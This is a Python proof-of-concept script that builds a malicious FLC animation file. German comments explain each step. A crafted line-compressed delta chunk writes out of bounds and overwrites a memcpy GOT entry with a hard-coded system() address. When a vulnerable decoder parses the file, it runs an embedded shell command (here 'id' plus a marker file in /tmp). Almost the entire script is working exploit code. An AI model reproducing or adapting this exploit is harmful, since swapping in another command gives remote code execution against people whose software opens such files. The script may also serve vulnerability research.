import struct

W = 0x200
MEMCPY_GOT_REL = 0x91FFB8
SYSTEM = 0x3f9f1f98

cmd = b"id>/tmp/flx_rce2 2>&1; echo RCE2_OK>>/tmp/flx_rce2"
cmdline = cmd + b'\x00'

def lc(start_line, lines, body):
    data = struct.pack('<HH', start_line, lines) + body
    if len(data) & 1:
        data += b'\x00'
    return struct.pack('<IH', 6 + len(data), 0x000c) + data

# Command an delta-Buffer (frame + 0x208 = start_line 1, skip 8)
chunkA = lc(1, 1, bytes([1, 8, len(cmd)]) + cmd)
# GOT schreiben: 0x48FF * 0x200 = 0x91FE00, +0xFF +0xB9 = 0x91FFB8
chunkB = lc(0x48FF, 1, bytes([2, 0xFF, 0x00, 0xB9, 4]) + struct.pack('<I', SYSTEM))
chunks = chunkA + chunkB
frame_data = struct.pack('<HH', 2, 0) + b'\x00'*6 + chunks
frame_chunk = struct.pack('<IH', 6 + len(frame_data), 0xf1fa) + frame_data
hdr = bytearray(128)
struct.pack_into('<I', hdr, 0, 128)
struct.pack_into('<H', hdr, 4, 0xaf12)
struct.pack_into('<H', hdr, 6, 1)
struct.pack_into('<H', hdr, 8, W)
struct.pack_into('<H', hdr, 10, 1)
struct.pack_into('<H', hdr, 12, 8)
struct.pack_into('<I', hdr, 16, 0x46)
out = bytes(hdr) + frame_chunk
open('/tmp/flx/rce2.flx','wb').write(out)
print('len', len(out), 'cmdlen', len(cmdline))
